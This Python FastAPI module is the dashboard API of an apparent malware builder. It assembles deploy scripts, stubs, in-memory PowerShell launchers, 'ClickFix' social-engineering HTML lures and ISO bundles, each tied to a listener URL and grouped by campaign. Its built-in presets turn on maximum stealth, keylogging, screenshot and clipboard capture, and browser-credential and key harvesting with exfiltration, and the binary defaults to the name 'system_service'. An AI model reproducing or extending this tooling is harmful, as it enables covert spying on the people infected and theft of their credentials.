"""Dashboard API for the payload builder and payload manifest."""

from __future__ import annotations

import asyncio
import hashlib
import json
import logging
import os
import shutil
import time
import zipfile
from pathlib import Path
from typing import Any
from uuid import uuid4

from fastapi import APIRouter, Depends, HTTPException, Query, Request
from fastapi.responses import FileResponse
from pydantic import BaseModel

from build.config_builder import build_config, config_hash, to_yaml
from build.iso import build_payload_iso
from build.pipeline import build_payload as run_build_pipeline
from build.ps_launcher import (
    generate_clickfix_command,
    generate_clickfix_html,
    generate_inmemory_ps_launcher,
)
from build.scripts import (
    generate_deploy_script,
    generate_stub_script,
)
from dashboard.routes.fleet_dashboard_api import get_current_user_api

logger = logging.getLogger(__name__)

router = APIRouter(prefix="/payloads", tags=["payload_dashboard"])

_ALLOWED_ARTIFACTS = {
    "config",
    "script",
    "binary",
    "stub",
    "launcher",
    "clickfix",
    "iso",
}
_MAX_JOBS = 200

_jobs: dict[str, dict[str, Any]] = {}


class PreviewRequest(BaseModel):
    form: dict[str, Any] = {}


class BuildRequest(BaseModel):
    form: dict[str, Any]
    artifacts: list[str] = ["config", "script"]


class TemplateRequest(BaseModel):
    name: str
    description: str = ""
    form: dict[str, Any] = {}


def _storage(request: Request):
    storage = getattr(request.app.state, "fleet_storage", None)
    if storage is None:
        storage = getattr(request.app.state, "payload_storage", None)
    if storage is None:
        raise HTTPException(503, "Payload storage unavailable")
    return storage


def _payloads_dir(request: Request) -> Path:
    cfg = getattr(request.app.state, "config", {}) or {}
    base = cfg.get("payload", {}).get("data_dir", "data/payloads")
    path = Path(str(base)).expanduser()
    path.mkdir(parents=True, exist_ok=True)
    return path


def _templates_file(request: Request) -> Path:
    cfg = getattr(request.app.state, "config", {}) or {}
    data_dir = Path(str(cfg.get("general", {}).get("data_dir", "./data"))).expanduser()
    return data_dir / "payload_templates.json"


def _load_saved_templates(request: Request) -> dict[str, dict[str, Any]]:
    path = _templates_file(request)
    if not path.exists():
        return {}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        return data if isinstance(data, dict) else {}
    except (OSError, json.JSONDecodeError):
        return {}


def _save_saved_templates(request: Request, templates: dict[str, dict[str, Any]]) -> None:
    path = _templates_file(request)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(templates, indent=2), encoding="utf-8")


def _preset_templates() -> dict[str, dict[str, Any]]:
    return {
        "stealth": {
            "description": "Maximum stealth, minimal capture",
            "form": {
                "stealth": {"level": "maximum"},
                "captures": {
                    "keyboard": {"enabled": True},
                    "screenshot": {"enabled": False},
                    "clipboard": {"enabled": False},
                },
                "report_interval": 120,
            },
        },
        "full_capture": {
            "description": "All capture modules enabled",
            "form": {
                "captures": {
                    "keyboard": {"enabled": True},
                    "mouse": {"enabled": True},
                    "screenshot": {"enabled": True},
                    "clipboard": {"enabled": True},
                    "window": {"enabled": True},
                    "audio": {"enabled": False},
                },
                "harvest": {"enabled": True},
            },
        },
        "harvest_only": {
            "description": "Credential harvesting without keystroke capture",
            "form": {
                "captures": {"keyboard": {"enabled": False}},
                "harvest": {
                    "enabled": True,
                    "sources": ["browser_creds", "keys", "browser_data"],
                    "exfil": True,
                },
            },
        },
    }


def _create_job() -> str:
    job_id = uuid4().hex
    _jobs[job_id] = {
        "job_id": job_id,
        "status": "queued",
        "progress": 0,
        "result": None,
        "error": None,
        "created_at": time.time(),
    }
    if len(_jobs) > _MAX_JOBS:
        oldest = sorted(_jobs, key=lambda k: _jobs[k]["created_at"])[: len(_jobs) - _MAX_JOBS]
        for key in oldest:
            _jobs.pop(key, None)
    return job_id


def _form_fleet_values(cfg: dict[str, Any], form: dict[str, Any]) -> dict[str, str]:
    raw_fleet = form.get("fleet")
    fleet_form: dict[str, Any] = raw_fleet if isinstance(raw_fleet, dict) else {}
    raw_cfg_fleet = cfg.get("fleet")
    cfg_fleet: dict[str, Any] = raw_cfg_fleet if isinstance(raw_cfg_fleet, dict) else {}
    raw_cfg_agent = cfg_fleet.get("agent")
    cfg_agent: dict[str, Any] = raw_cfg_agent if isinstance(raw_cfg_agent, dict) else {}
    return {
        "payload_id": str(cfg.get("payload_id", "")),
        "listener_url": str(form.get("listener_url") or ""),
        "fleet_url": str(
            form.get("controller_url")
            or fleet_form.get("controller_url")
            or cfg_agent.get("controller_url", "")
        ),
        "enrollment_key": str(
            form.get("enrollment_key")
            or fleet_form.get("enrollment_key")
            or cfg_agent.get("enrollment_key", "")
        ),
    }


def _write_artifact_record(kind: str, path: Path) -> dict[str, Any]:
    data = path.read_bytes()
    return {
        "kind": kind,
        "path": str(path),
        "size": len(data),
        "sha256": hashlib.sha256(data).hexdigest(),
    }


def ensure_bundle_zip(
    request: Request,
    payload: dict[str, Any],
    *,
    run_command: str = "",
    preset_id: str = "",
) -> Path:
    """Create/refresh ``bundle.zip`` for a payload manifest."""
    payload_ref = str(payload.get("payload_id") or payload.get("id") or "payload")
    payload_dir = _payloads_dir(request) / payload_ref
    payload_dir.mkdir(parents=True, exist_ok=True)
    zip_path = payload_dir / "bundle.zip"
    if zip_path.is_file() and not run_command and not preset_id:
        return zip_path
    artifacts = list(payload.get("artifacts", []) or [])
    manifest_data = {
        "id": payload.get("id", ""),
        "payload_id": payload.get("payload_id", ""),
        "name": payload.get("name", ""),
        "campaign": payload.get("campaign", ""),
        "tags": payload.get("tags", []),
        "target_os": payload.get("target_os", ""),
        "target_arch": payload.get("target_arch", ""),
        "level": payload.get("level", "standard"),
        "config_hash": payload.get("config_hash", ""),
        "enrollment_key": payload.get("enrollment_key", ""),
        "preset": preset_id,
        "run_command": run_command,
        "artifacts": [
            {
                "kind": a.get("kind", ""),
                "name": Path(str(a.get("path", ""))).name,
                "size": a.get("size", 0),
                "sha256": a.get("sha256", ""),
            }
            for a in artifacts
            if a.get("kind") != "bundle"
        ],
    }
    seen: set[str] = set()
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for art in artifacts:
            kind = str(art.get("kind", ""))
            if kind == "bundle":
                continue
            path = Path(str(art.get("path", "")))
            if not path.is_file():
                continue
            name = path.name
            if name in seen:
                name = f"{kind}-{name}"
            seen.add(name)
            zf.write(path, arcname=name)
        zf.writestr("manifest.json", json.dumps(manifest_data, indent=2))
    return zip_path


def _build_sync_artifacts(
    request: Request,
    storage: Any,
    form: dict[str, Any],
    artifacts: list[str],
) -> tuple[dict[str, Any], list[dict[str, Any]]]:
    cfg = build_config(form)
    yaml_text = to_yaml(cfg)
    payload_id = str(cfg["payload_id"])
    target = str(
        form.get("target_os") or cfg.get("payload", {}).get("default_target", "linux")
    ).lower()
    level = str(form.get("build_level") or "standard").lower()
    if level not in ("standard", "hardened", "maximum"):
        level = "standard"
    payload_dir = _payloads_dir(request) / payload_id
    payload_dir.mkdir(parents=True, exist_ok=True)
    config_path = payload_dir / "config.yaml"
    config_path.write_text(yaml_text, encoding="utf-8")

    values = _form_fleet_values(cfg, form)
    binary_name = ""
    if "binary" in artifacts:
        binary_name = str(form.get("output_name") or "system_service")

    built: list[dict[str, Any]] = []
    if "config" in artifacts:
        built.append(_write_artifact_record("config", config_path))

    if "script" in artifacts:
        filename, script_text = generate_deploy_script(
            target,
            cfg,
            config_yaml=yaml_text,
            payload_id=values["payload_id"],
            listener_url=values["listener_url"],
            fleet_url=values["fleet_url"],
            enrollment_key=values["enrollment_key"],
            binary_name=binary_name,
        )
        script_path = payload_dir / filename
        script_path.write_text(script_text, encoding="utf-8")
        built.append(_write_artifact_record("script", script_path))

    stub_filename = ""
    stub_text = ""
    if "stub" in artifacts:
        stub_filename, stub_text = generate_stub_script(
            target,
            values["listener_url"],
            values["payload_id"],
            auto_install=bool(cfg.get("service", {}).get("auto_install", False)),
        )
        stub_path = payload_dir / stub_filename
        stub_path.write_text(stub_text, encoding="utf-8")
        built.append(_write_artifact_record("stub", stub_path))

    launcher_filename = ""
    launcher_text = ""
    if "launcher" in artifacts:
        launcher_filename, launcher_text = generate_inmemory_ps_launcher(
            target,
            cfg,
            config_yaml=yaml_text,
            payload_id=values["payload_id"],
            listener_url=values["listener_url"],
            fleet_url=values["fleet_url"],
            enrollment_key=values["enrollment_key"],
            binary_name=binary_name,
        )
        launcher_path = payload_dir / launcher_filename
        launcher_path.write_text(launcher_text, encoding="utf-8")
        built.append(_write_artifact_record("launcher", launcher_path))

    clickfix_filename = ""
    clickfix_html = ""
    if "clickfix" in artifacts:
        command = generate_clickfix_command(
            target,
            cfg,
            config_yaml=yaml_text,
            payload_id=values["payload_id"],
            listener_url=values["listener_url"],
            fleet_url=values["fleet_url"],
            enrollment_key=values["enrollment_key"],
        )
        clickfix_filename, clickfix_html = generate_clickfix_html(target, command)
        clickfix_path = payload_dir / clickfix_filename
        clickfix_path.write_text(clickfix_html, encoding="utf-8")
        built.append(_write_artifact_record("clickfix", clickfix_path))

    if "iso" in artifacts:
        script_name = ""
        script_body = ""
        for art in built:
            if art.get("kind") == "script":
                sp = Path(str(art.get("path", "")))
                if sp.is_file():
                    script_name = sp.name
                    script_body = sp.read_text(encoding="utf-8")
                break
        iso_bytes = build_payload_iso(
            payload_id=values["payload_id"],
            target=target,
            config_yaml=yaml_text,
            script_name=script_name,
            script_text=script_body,
            stub_name=stub_filename,
            stub_text=stub_text,
            launcher_text=launcher_text,
            clickfix_html=clickfix_html,
            manifest={
                "payload_id": values["payload_id"],
                "name": str(form.get("name") or ""),
                "target_os": target,
                "listener_url": values["listener_url"],
                "fleet_url": values["fleet_url"],
            },
        )
        iso_path = payload_dir / f"{values['payload_id'][:16] or 'bundle'}.iso"
        iso_path.write_bytes(iso_bytes)
        built.append(_write_artifact_record("iso", iso_path))

    enrollment_key = str(
        form.get("enrollment_key") or (form.get("fleet") or {}).get("enrollment_key") or ""
    )
    manifest = {
        "id": uuid4().hex,
        "name": str(form.get("name") or f"payload-{payload_id[:8]}"),
        "campaign": str(form.get("campaign") or ""),
        "tags": list(form.get("tags") or []) if isinstance(form.get("tags"), list) else [],
        "target_os": target,
        "target_arch": str(form.get("target_arch") or ""),
        "level": level,
        "config_yaml": yaml_text,
        "config_hash": config_hash(yaml_text),
        "payload_id": payload_id,
        "enrollment_key": enrollment_key,
        "artifacts": built,
    }
    storage.create_payload(manifest)
    created = storage.get_payload(manifest["id"])
    return created or manifest, built


async def _run_build_job(
    job_id: str,
    request: Request,
    storage: Any,
    form: dict[str, Any],
    artifacts: list[str],
) -> None:
    job = _jobs[job_id]
    job["status"] = "running"
    job["progress"] = 10
    try:
        manifest, built = await asyncio.to_thread(
            _build_sync_artifacts, request, storage, form, artifacts
        )
        payload_dir = _payloads_dir(request) / str(manifest["payload_id"])
        config_path = payload_dir / "config.yaml"

        if "binary" in artifacts:
            job["progress"] = 40
            target = str(manifest["target_os"])
            level = str(manifest["level"])
            output_name = str(form.get("output_name") or "system_service")
            result = await asyncio.to_thread(
                run_build_pipeline,
                str(config_path),
                target,
                level,
                str(payload_dir),
                output_name,
                True,
            )
            if "error" in result:
                job["status"] = "error"
                job["error"] = str(result.get("error"))
                if result.get("details"):
                    job["error"] = f"{job['error']}: {result['details']}"
                job["progress"] = 100
                job["result"] = {
                    "payload_id": manifest["payload_id"],
                    "id": manifest["id"],
                    "artifacts": built,
                }
                return
            built.append(
                {
                    "kind": "binary",
                    "path": result["artifact_path"],
                    "size": result["size"],
                    "sha256": result["sha256"],
                }
            )
            await asyncio.to_thread(storage.update_payload_artifacts, manifest["id"], built)
            manifest = storage.get_payload(manifest["id"]) or manifest

        job["status"] = "done"
        job["progress"] = 100
        job["result"] = {
            "id": manifest["id"],
            "payload_id": manifest["payload_id"],
            "config_hash": manifest["config_hash"],
            "artifacts": manifest.get("artifacts", built),
        }
    except ValueError as exc:
        job["status"] = "error"
        job["error"] = str(exc)
    except Exception as exc:  # pragma: no cover - defensive
        logger.error("Payload build job failed: %s", exc, exc_info=True)
        job["status"] = "error"
        job["error"] = f"build failed: {exc}"


# ------------------------------------------------------------------
# Endpoints
# ------------------------------------------------------------------


@router.get("/templates")
async def list_templates(
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    presets = _preset_templates()
    saved = await asyncio.to_thread(_load_saved_templates, request)
    templates: list[dict[str, Any]] = []
    for name, item in {**presets, **saved}.items():
        templates.append(
            {
                "name": name,
                "description": item.get("description", ""),
                "form": item.get("form", {}),
                "preset": name in presets and name not in saved,
            }
        )
    return {"templates": templates}


@router.post("/templates")
async def save_template(
    body: TemplateRequest,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    if not body.name.strip():
        raise HTTPException(400, "Template name is required")
    saved = await asyncio.to_thread(_load_saved_templates, request)
    saved[body.name.strip()] = {
        "description": body.description,
        "form": body.form,
    }
    await asyncio.to_thread(_save_saved_templates, request, saved)
    return {"status": "saved", "name": body.name.strip()}


@router.get("/defaults")
async def payload_defaults(
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    manager = getattr(request.app.state, "listener_manager", None)
    status = {}
    if manager is not None:
        try:
            status = await asyncio.to_thread(manager.status)
        except Exception:
            status = {}
    host = str(status.get("host") or "127.0.0.1")
    if host in ("0.0.0.0", "::"):
        host = "localhost"
    port = int(status.get("port") or 8000)
    base_url = str(request.base_url).rstrip("/")
    public_listener = (
        os.environ.get("PUBLIC_LISTENER_URL")
        or status.get("public_listener_url")
        or f"http://{host}:{port}/ingest"
    )
    public_dashboard = (
        os.environ.get("PUBLIC_DASHBOARD_URL")
        or status.get("public_dashboard_url")
        or f"{base_url}/api/v1/fleet"
    )
    listener_running = bool(status.get("running", False))
    return {
        "listener_url": public_listener,
        "public_listener_url": public_listener,
        "server_public_key": status.get("public_key", ""),
        "controller_url": public_dashboard,
        "public_dashboard_url": public_dashboard,
        "payload_id": uuid4().hex,
        "target_os": "linux",
        "listener_running": listener_running,
        "listener_hint": (
            "" if listener_running else "Listener not running — Deploy will start it automatically"
        ),
    }


@router.post("/preview")
async def preview_payload(
    body: PreviewRequest,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    form = dict(body.form or {})
    warnings: list[str] = []

    if not str(form.get("server_public_key") or "").strip():
        manager = getattr(request.app.state, "listener_manager", None)
        key = ""
        if manager is not None:
            try:
                status = await asyncio.to_thread(manager.status)
                key = str(status.get("public_key") or "")
            except Exception:
                key = ""
        if key:
            form["server_public_key"] = key
            warnings.append("Server public key auto-filled from the listener")
        else:
            warnings.append("No server public key yet — Deploy will generate one automatically.")

    try:
        cfg = await asyncio.to_thread(build_config, form)
    except ValueError as exc:
        message = str(exc)
        if "server_public_key is required" in message:
            fallback = dict(form)
            fallback["encryption_enabled"] = False
            try:
                cfg = await asyncio.to_thread(build_config, fallback)
            except ValueError as inner:
                raise HTTPException(400, str(inner)) from inner
            warnings.append(
                "Encryption is disabled in this preview until the listener key is generated."
            )
        else:
            raise HTTPException(400, message) from exc

    yaml_text = to_yaml(cfg)
    if not cfg.get("fleet", {}).get("agent", {}).get("controller_url"):
        warnings.append("Fleet controller URL is empty; fleet commands will not work")
    if not cfg.get("fleet", {}).get("agent", {}).get("enrollment_key"):
        warnings.append("No enrollment key set")
    if not cfg.get("encryption", {}).get("enabled", False) and not any(
        "server public key" in w.lower() for w in warnings
    ):
        warnings.append("Encryption is disabled")

    clickfix_command = ""
    try:
        target = str(
            form.get("target_os") or cfg.get("payload", {}).get("default_target", "linux")
        ).lower()
        values = _form_fleet_values(cfg, form)
        clickfix_command = await asyncio.to_thread(
            generate_clickfix_command,
            target,
            cfg,
            config_yaml=yaml_text,
            payload_id=values["payload_id"],
            listener_url=values["listener_url"],
            fleet_url=values["fleet_url"],
            enrollment_key=values["enrollment_key"],
        )
    except Exception:
        clickfix_command = ""
    return {
        "config_yaml": yaml_text,
        "config_hash": config_hash(yaml_text),
        "warnings": warnings,
        "payload_id": cfg.get("payload_id", ""),
        "clickfix_command": clickfix_command,
    }


@router.post("/build")
async def start_build(
    body: BuildRequest,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    storage = _storage(request)
    artifacts = [a for a in (body.artifacts or []) if a in _ALLOWED_ARTIFACTS]
    if not artifacts:
        raise HTTPException(400, "At least one valid artifact kind is required")
    # Validate the form early so errors surface synchronously
    try:
        await asyncio.to_thread(build_config, body.form)
    except ValueError as exc:
        raise HTTPException(400, str(exc)) from exc
    job_id = _create_job()
    if "binary" in artifacts:
        task = asyncio.create_task(_run_build_job(job_id, request, storage, body.form, artifacts))
        request.app.state._last_build_task = task
    else:
        await _run_build_job(job_id, request, storage, body.form, artifacts)
    return {"job_id": job_id}


@router.get("/jobs/{job_id}")
async def get_job(
    job_id: str,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    job = _jobs.get(job_id)
    if job is None:
        raise HTTPException(404, "Job not found")
    return job


@router.get("")
async def list_payloads(
    request: Request,
    limit: int = Query(100, ge=1, le=500),
    offset: int = Query(0, ge=0),
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    storage = _storage(request)
    payloads = await asyncio.to_thread(storage.list_payloads, limit, offset)
    return {"payloads": payloads, "total": len(payloads)}


@router.get("/{payload_ref}/download/bundle")
async def download_bundle(
    payload_ref: str,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> FileResponse:
    storage = _storage(request)
    payload = await asyncio.to_thread(storage.get_payload, payload_ref)
    if payload is None:
        raise HTTPException(404, "Payload not found")
    path = await asyncio.to_thread(ensure_bundle_zip, request, payload)
    return FileResponse(
        str(path),
        filename=f"{payload_ref}-bundle.zip",
        media_type="application/zip",
    )


@router.get("/{payload_ref}/download/{kind}")
async def download_artifact(
    payload_ref: str,
    kind: str,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> FileResponse:
    storage = _storage(request)
    payload = await asyncio.to_thread(storage.get_payload, payload_ref)
    if payload is None:
        raise HTTPException(404, "Payload not found")
    artifact = next((a for a in payload.get("artifacts", []) if a.get("kind") == kind), None)
    if artifact is None:
        raise HTTPException(404, f"Artifact '{kind}' not found")
    path = Path(str(artifact.get("path", "")))
    if not path.is_file():
        raise HTTPException(404, "Artifact file missing")
    return FileResponse(str(path), filename=path.name)


@router.get("/{payload_ref}")
async def get_payload(
    payload_ref: str,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    storage = _storage(request)
    payload = await asyncio.to_thread(storage.get_payload, payload_ref)
    if payload is None:
        raise HTTPException(404, "Payload not found")
    return dict(payload)


@router.delete("/{payload_ref}")
async def delete_payload(
    payload_ref: str,
    request: Request,
    user: str = Depends(get_current_user_api),
) -> dict[str, Any]:
    storage = _storage(request)
    payload = await asyncio.to_thread(storage.get_payload, payload_ref)
    if payload is None:
        raise HTTPException(404, "Payload not found")
    await asyncio.to_thread(storage.delete_payload, payload["id"])
    base = _payloads_dir(request)
    for ref in (payload.get("payload_id"), payload.get("id")):
        if ref:
            target = base / str(ref)
            if target.exists() and target.resolve().is_relative_to(base.resolve()):
                shutil.rmtree(target, ignore_errors=True)
    return {"status": "deleted", "id": payload["id"]}
